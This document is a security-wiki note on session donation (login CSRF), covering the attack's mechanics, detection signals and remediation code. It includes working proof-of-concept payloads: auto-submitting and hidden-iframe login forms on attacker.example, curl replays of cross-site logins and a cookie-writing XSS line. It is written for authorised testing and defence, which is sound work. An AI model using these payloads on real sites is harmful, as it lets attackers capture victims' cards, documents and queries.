# Session Donation

Session donation runs the theft backwards: instead of taking the victim's session, the attacker *gives* the victim an authenticated session belonging to the attacker, so that everything the victim subsequently types — a search query, a credit-card number, an uploaded document — is written into the attacker's account.

> [!warning] Authorised use only
> A donation proof deliberately causes a real person to enter real data into an account they do not own. Even in a test environment this can capture live payment details, personal documents or credentials, and outside one it is straightforward data theft. Test only with written authorisation, drive the "victim" browser yourself using an account you control, and use synthetic card and document data — never a colleague's real details, and never a production user.

---

## Overview

Every session-management attack asks who owns the identifier and who owns the account. Donation is the quadrant most testers never check:

| Attack | Whose identifier | Whose account | Value flows |
| --- | --- | --- | --- |
| **Session hijacking** | Victim's, stolen | Victim's | Attacker reads victim's data |
| **Session fixation** | Attacker's, planted *pre-auth* | Victim's, after they log in | Attacker reads victim's data |
| **Session donation** | Attacker's, planted *post-auth* | **Attacker's** | **Victim writes data into attacker's account** |
| **Pre-account hijacking** | Victim's | Attacker pre-registered it | Attacker inherits the account later |

The insight is that an account is not only a place data comes *out* of — it is a place data goes *in* to. If the attacker can silently place their own authenticated session into the victim's browser and the application never makes it unmistakably clear whose account is on screen, the victim keeps working. The card they enrol funds the attacker's balance. The file they upload lands in the attacker's storage. The search they run appears in the attacker's history.

The mechanism was formalised as **login CSRF** by Adam Barth, Collin Jackson and John C. Mitchell in *Robust Defenses for Cross-Site Request Forgery* (ACM CCS 2008). Their abstract introduces it as "a new variation on CSRF attacks, login CSRF, in which the attacker forges a cross-site request to the login form, logging the victim into the honest web site as the attacker", and notes the severity "can be as severe as a cross-site scripting vulnerability". The paper reports that "many web sites, including Yahoo, PayPal, and Google, are vulnerable to login CSRF".

The three worked cases in that paper are still the best illustrations of the impact classes:

- **Search history.** "An attacker can spy on a user's search history by logging the user into the search engine as the attacker… The user's search queries are then stored in the attacker's search history, and the attacker can retrieve the queries by logging into his or her own account."
- **PayPal.** The victim visits a malicious merchant, chooses to pay with PayPal, is silently logged into the *merchant's* PayPal account, and enrols a credit card to fund the purchase — "but the credit card has actually been added to the merchant's PayPal account."
- **iGoogle.** The attacker authors an inline gadget on their own personalised homepage, then logs the victim in as the attacker and frames iGoogle. "Google believes the victim to be the attacker and serves the attacker's gadget to the victim, letting the attacker run script in the `https://www.google.com` origin." A donation that escalates into origin-level script execution.

> [!note] Scope of this note
> [[Session-Fixation]] owns the pre-authentication variant and the regeneration fix. [[Cross-site-Request-Forgery-(CSRF-XSRF)]] owns CSRF generally and [[CSRF-Token-Flaws]] owns token design. **This note owns the donated-session direction: why an unauthenticated login endpoint is a data-exfiltration primitive, and what makes the victim fail to notice.**

---

## How It Works

### Login CSRF, request by request

Nothing exotic happens. The attacker's page issues a cross-site request to the target's login endpoint carrying the attacker's own credentials, and the browser stores the resulting session cookie as a first-party cookie for the target origin:

```html
<!-- attacker.example/pay.html — auto-submitting login form -->
<!DOCTYPE html>
<body onload="document.forms[0].submit()">
  <form action="https://target.example/login" method="POST">
    <input type="hidden" name="username" value="attacker@mail.invalid">
    <input type="hidden" name="password" value="Attacker-Password-123">
  </form>
  <p>Redirecting you to checkout…</p>
</body>
```

```http
POST /login HTTP/1.1
Host: target.example
Origin: https://attacker.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 58

username=attacker%40mail.invalid&password=Attacker-Password-123
```

```http
HTTP/1.1 302 Found
Location: /dashboard
Set-Cookie: SID=8c1f5b0e9a7d4c22b6e0f3a1d5c98e47; Path=/; HttpOnly
```

The victim's browser now holds a valid authenticated session for `target.example` — the attacker's session. Any subsequent navigation the victim makes to the target, by any route, carries it.

Two details make this work where ordinary CSRF would fail:

1. **The attacker knows both sides of the credential.** Defences that rely on the attacker not being able to read a value — double-submit cookies, hidden tokens fetched from the attacker's *own* session — are useless, because the attacker can log in themselves, harvest the token, and embed it in the forged form. A login CSRF token is only meaningful if it is **bound to a pre-session cookie in the victim's browser** that the attacker cannot read or set.
2. **The response is a `Set-Cookie`, not a read.** `SameSite` restricts when cookies are *sent*, not whether a cross-site navigation's response may *set* one. A `SameSite=Lax` session cookie set by this response will be sent on the victim's subsequent top-level navigations exactly as if they had logged in themselves.

Where `SameSite` does help is the other direction: if the login form's CSRF token is bound to a `SameSite=Lax` or `Strict` pre-session cookie, that cookie is **not** sent with the attacker's cross-site POST, so the token cannot validate and the forged login fails. The defence is the binding, and `SameSite` is what makes the binding hold.

### Delivery routes that are not login CSRF

| Route | Mechanism |
| --- | --- |
| **Cookie tossing** | A page on a sibling subdomain sets `Set-Cookie: SID=<attacker session>; Domain=target.example; Path=/`. No login request is needed at all — see [[Session-Fixation]] for the same primitive used pre-auth |
| **URL-borne identifier** | `https://target.example/?SID=<attacker session>` where the app accepts session identifiers from the query string |
| **XSS on the target origin** | `document.cookie = "SID=<attacker session>; path=/"` — `HttpOnly` blocks reading, not writing |
| **Physical / kiosk** | An attacker-authenticated browser profile left on a shared machine, a QR code on a poster, a public terminal |
| **Malicious extension or proxy** | Direct cookie-jar write, or a MITM injecting `Set-Cookie` on any plaintext response for the origin |
| **Deep link into a "shared" workspace** | An invitation link that silently switches the active tenant or organisation without re-authenticating |

### Why the victim does not notice

Donation is a user-interface failure as much as a protocol one. The application usually *is* displaying whose account it is — in a 12-pixel avatar in a corner the victim has no reason to look at, while a checkout flow demands their attention elsewhere. Reliable amplifiers:

- The flow the victim is in was started by the attacker's page, so the victim expects to be "somewhere new".
- The account name shown is a plausible generic (`Guest`, `Checkout`, an empty profile) rather than a name the victim would recognise as wrong.
- The application shows an empty cart, empty history or empty file list — indistinguishable from a fresh login.
- Products that support tenant switching often display the tenant name, not the user identity.

---

## Finding It

### 1. Is the login endpoint CSRF-protected at all?

This is the single check that decides whether donation is a one-click attack. Replay a login from a clean context with the token removed, then with a token harvested from a *different* browser profile:

```bash
# a) No token at all
curl -s -i -X POST https://target.example/login \
     -H 'Origin: https://attacker.example' \
     -d 'username=attacker%40mail.invalid&password=Attacker-Password-123' \
  | grep -iE '^(HTTP|location|set-cookie)'

# b) A token harvested from the ATTACKER's own session, replayed with no matching cookie
TOKEN=$(curl -s https://target.example/login | grep -oP 'name="csrf" value="\K[^"]+')
curl -s -i -X POST https://target.example/login \
     -H 'Origin: https://attacker.example' \
     -d "csrf=$TOKEN&username=attacker%40mail.invalid&password=Attacker-Password-123" \
  | grep -iE '^(HTTP|location|set-cookie)'
```

A `302` plus a `Set-Cookie` in either case is the finding. Case (b) is the one that catches "we have a CSRF token on login" implementations where the token is a stateless HMAC of nothing user-specific.

### 2. Does the application accept a cross-site login at all?

```bash
# Fetch Metadata: does the server reject a cross-site POST to /login?
curl -s -i -X POST https://target.example/login \
     -H 'Sec-Fetch-Site: cross-site' -H 'Sec-Fetch-Mode: navigate' \
     -H 'Sec-Fetch-Dest: document' -H 'Origin: https://attacker.example' \
     -d 'username=a&password=b' | head -1
```

### 3. Identity-visibility review

Walk the highest-value flows — add payment method, upload document, enter a credential, submit a form containing personal data — and at each step ask: *if I were logged in as somebody else, what on this screen would tell me?* Record the answer per screen. "A silhouette avatar in the header" is a finding in a checkout flow.

### 4. Silent re-login and session replacement

Test what happens when a login request arrives while a **different** user's session is already active:

```bash
# Already authenticated as victim@example.com, force a login as attacker
curl -s -i -b 'SID=<victim session>' -X POST https://target.example/login \
     -d 'username=attacker%40mail.invalid&password=Attacker-Password-123' \
  | grep -iE '^(HTTP|set-cookie)'
```

A silent swap with no warning is what makes the attack invisible. A prompt — "You are signed in as victim@example.com. Sign out and continue as attacker@mail.invalid?" — kills it.

### 5. Downstream sensitivity

Once a donated session is established, enumerate what the victim can be induced to contribute: payment instruments, bank linking, document upload, address book import, API key entry, "connect your account" OAuth authorisations, and any feature that records history. Each is a separate impact statement in the report.

---

## Exploitation

### End-to-end proof, PayPal-shaped

The following is the reproduction pattern for a payments target. Substitute your two controlled accounts.

**Step 1 — attacker's page silently logs the victim in as the attacker:**

```html
<!DOCTYPE html>
<html>
<body>
  <h2>Complete your purchase</h2>
  <iframe name="sink" style="display:none"></iframe>
  <form id="f" action="https://target.example/login" method="POST" target="sink">
    <input type="hidden" name="username" value="attacker@mail.invalid">
    <input type="hidden" name="password" value="Attacker-Password-123">
  </form>
  <script>
    document.getElementById('f').submit();
    // Give the Set-Cookie time to land, then send the victim into the real site.
    setTimeout(function () {
      location = 'https://target.example/wallet/add-card?return=/checkout';
    }, 1500);
  </script>
</body>
</html>
```

The hidden `iframe` matters: it keeps the login response off-screen so the victim never sees the target's dashboard flash past. This only works while the target permits framing; a `Content-Security-Policy: frame-ancestors 'none'` or `X-Frame-Options: DENY` on the login response forces the attacker back to a visible top-level navigation, which is noisier. See [[Clickjacking]] for the framing controls.

**Step 2 — the victim, believing they are enrolling a card for their own purchase:**

```http
POST /wallet/add-card HTTP/1.1
Host: target.example
Cookie: SID=8c1f5b0e9a7d4c22b6e0f3a1d5c98e47
Content-Type: application/x-www-form-urlencoded

number=4111111111111111&exp=12%2F29&cvc=123&name=Victim+Name
```

```http
HTTP/1.1 302 Found
Location: /wallet
```

**Step 3 — the attacker logs into their own account from their own browser and the instrument is there:**

```http
GET /wallet HTTP/1.1
Host: target.example
Cookie: SID=<attacker's own, separately obtained session>
```

```http
HTTP/1.1 200 OK

Cards on file:
  •••• 1111  exp 12/29  Victim Name        <-- added by the victim
```

Screenshot the wallet from the attacker's independent session. That, not the donated one, is the evidence — it proves the data crossed an account boundary.

### Variants worth testing

- **History harvesting.** Donate the session, let the victim use a search, messaging or AI-assistant feature, then read the transcript from the attacker's account. This is the Barth *et al.* search-history case and needs no payment flow at all.
- **Upload capture.** Any "attach a document", "import contacts" or "sync your files" feature turns a donated session into a document exfiltration channel.
- **Credential capture via account linking.** If the donated account can initiate an OAuth "connect your provider" flow, the victim may authorise their *real* third-party account into the attacker's app account — see [[OAuth-State-CSRF-and-Account-Linking]].
- **Donation into a script-execution primitive.** The iGoogle case: if the attacker's account can host content that renders in the origin — a custom theme, a gadget, a stored template, a saved report with HTML — the donated session becomes stored XSS in the victim's browser on the target origin. See [[Cross-Site-Scripting(XSS)]].
- **Tenant-level donation.** In B2B products, donating an *organisation* context rather than a user identity is often easier and equally effective, because tenant switching frequently skips re-authentication.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Confidentiality | High — any data the victim enters after the donation is written into an account the attacker controls: card numbers, documents, queries, messages |
| Integrity | Medium to High — the attacker's account accrues state that appears, in the target's records, to have been created legitimately |
| Attribution | The application's own logs show the *attacker's* account performing everything, which is unhelpfully honest and helpfully deniable for the attacker |
| Escalation | Where the donated account can serve content into the origin, donation becomes origin-level script execution (the iGoogle case) |
| Severity | Medium in a low-value app; **High to Critical** where the post-login flow collects payment instruments, documents or credentials |
| Primary CWEs | [CWE-352](https://cwe.mitre.org/data/definitions/352.html), [CWE-384](https://cwe.mitre.org/data/definitions/384.html), [CWE-565](https://cwe.mitre.org/data/definitions/565.html) |
| OWASP WSTG | WSTG-SESS-05 (CSRF), WSTG-SESS-03 (fixation family) |
| OWASP Top 10 | A07:2021 — Identification and Authentication Failures; A01:2021 where it crosses an account boundary |

---

## Detection

Donation looks, from the server's perspective, like a normal login followed by normal use. Detection has to correlate the *shape* of the session, not the individual requests.

### Login-time signals

| Signal | Meaning |
| --- | --- |
| `POST /login` with `Sec-Fetch-Site: cross-site` | A cross-site login attempt — legitimate logins are `same-origin`. Log it even if you also block it |
| `POST /login` with an `Origin` or `Referer` from an unrelated host | Same signal for clients that do not send Fetch Metadata |
| A successful login for account A arriving on a connection that already carried a valid session for account B | Either an account switch or a donation; both deserve a record |
| Many successful logins for one account from many unrelated client IPs in a short window | One attacker account being donated to a stream of victims — the strongest signal available |

### Post-login signals

- A **payment instrument or bank account added minutes after a login from an anomalous origin**, especially where the cardholder name does not match the account holder's name.
- Uploaded documents whose metadata (author, organisation, device) is inconsistent across one account.
- An account with a long history of logins from a single ASN suddenly logging in from dozens.
- Search or message history for one account arriving from many distinct device fingerprints.

### Application instrumentation

```text
auth.login  user=attacker@mail.invalid  sec_fetch_site=cross-site  origin=https://attacker.example
            prior_session_user=victim@example.com  -> ALERT: cross-site login replacing a live session
```

Emitting `prior_session_user` on every login is a five-line change and turns an invisible attack into a single log line.

---

## Remediation

### 1. CSRF-protect the login endpoint, bound to a pre-session cookie

The login form is the one form people forget to protect, on the reasoning that there is nothing to protect yet. There is: the identity of the account the browser is about to be bound to.

The token must be tied to a cookie the attacker cannot set or read in the victim's browser:

```php
<?php
// Issue a pre-session cookie plus a bound token when rendering the login form.
session_start();
if (empty($_SESSION['login_csrf'])) {
    $_SESSION['login_csrf'] = bin2hex(random_bytes(32));
}
$token = $_SESSION['login_csrf'];
?>
<form method="post" action="/login">
  <input type="hidden" name="login_csrf" value="<?= htmlspecialchars($token, ENT_QUOTES) ?>">
  <!-- username / password fields -->
</form>
```

```php
<?php
// On POST: compare in constant time, then regenerate before writing identity.
session_start();
$sent = (string)($_POST['login_csrf'] ?? '');
if (!hash_equals($_SESSION['login_csrf'] ?? '', $sent)) {
    http_response_code(403);
    exit("bad request\n");
}
// ... verify credentials ...
session_regenerate_id(true);
$_SESSION['user'] = $username;
unset($_SESSION['login_csrf']);
```

Set that pre-session cookie `SameSite=Lax` (or `Strict`) and `__Host-`-prefixed, so it is neither sent with the attacker's cross-site POST nor settable from a sibling subdomain.

### 2. Reject cross-site state-changing requests at the edge

```nginx
# Reject cross-site POSTs to authentication endpoints. Allow requests with no
# Sec-Fetch-Site header through (older clients), and validate Origin for those.
location = /login {
    if ($http_sec_fetch_site = "cross-site") { return 403; }
    proxy_pass http://app;
}
```

See [[Fetch-Metadata-Headers]] for the full resource-isolation policy and the compatibility caveats. Barth *et al.* proposed exactly this class of defence — a header stating the request's initiator — and the `Origin` header they specified is now universally available; checking it on every authentication POST is the minimum bar.

### 3. Make identity unmistakable in sensitive flows

Every screen that collects money, documents or credentials should state the account it will save into, in text, at the point of entry:

```text
Adding a card to:  attacker@mail.invalid          [ Not you? Sign out ]
```

This is the control that survives every future protocol bypass, and it costs nothing.

### 4. Refuse silent session replacement

If a login request arrives on a connection that already carries a valid session for a *different* principal, do not swap it silently. Show an interstitial naming both accounts and require an explicit choice. This also improves genuine multi-account usability.

### 5. Re-authenticate before high-value writes

Requiring the password or a WebAuthn assertion before enrolling a payment instrument, changing an email address, or adding an API key removes the attack's payoff: the victim cannot satisfy a challenge for an account whose credentials they do not have. This is the single most effective business-logic control here.

### 6. Regenerate, scope and prefix the session cookie

`session_regenerate_id(true)` at login, `__Host-` prefix, `Secure`, `HttpOnly`, `SameSite=Lax`. Together these close the cookie-tossing and URL-borne delivery routes, leaving only login CSRF — which step 1 handles.

### 7. Do not accept a session identifier from the URL

A donated session delivered by link is the lowest-effort variant of this attack and exists only where the application reads identifiers from query strings or path parameters.

---

## References

- [Adam Barth, Collin Jackson, John C. Mitchell — *Robust Defenses for Cross-Site Request Forgery*, ACM CCS 2008](https://seclab.stanford.edu/websec/csrf/csrf.pdf)
- [OWASP WSTG — 4.6.5 Testing for Cross Site Request Forgery (WSTG-SESS-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/05-Testing_for_Cross_Site_Request_Forgery)
- [OWASP Cheat Sheet — Cross-Site Request Forgery Prevention: Login CSRF](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [CWE-352 — Cross-Site Request Forgery (CSRF)](https://cwe.mitre.org/data/definitions/352.html)
- [MDN — `Origin` request header](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Origin)
- [MDN — `Sec-Fetch-Site` request header](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site)
- [W3C — Fetch Metadata Request Headers](https://www.w3.org/TR/fetch-metadata/)
- [MDN — `Set-Cookie`: `SameSite` attribute](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#samesitesamesite-value)

---

## Related

- [[Session-Fixation]] — the pre-authentication mirror image; same primitives, opposite direction of data flow.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the parent technique that delivers the forged login.
- [[CSRF-Token-Flaws]] — why a token the attacker can mint for themselves is no defence on a login form.
- [[SameSite-Cookie-Bypass]] — what `SameSite` does and does not stop for cross-site logins.
- [[Fetch-Metadata-Headers]] — `Sec-Fetch-Site` as a server-side cross-site request filter.
- [[Clickjacking]] — framing controls that decide whether the donated login can be hidden from the victim.
- [[OAuth-State-CSRF-and-Account-Linking]] — account-linking flows that let a donated session capture a real third-party identity.
- [[Cross-Site-Scripting(XSS)]] — the escalation path when the attacker's account can render content in the origin.
- [[Types-of-Session-Hijacking]] — the wider taxonomy this attack is usually missing from.
- [[Business-Logic-Vulnerabilities]] — identity-visibility and re-authentication failures as logic flaws rather than protocol flaws.
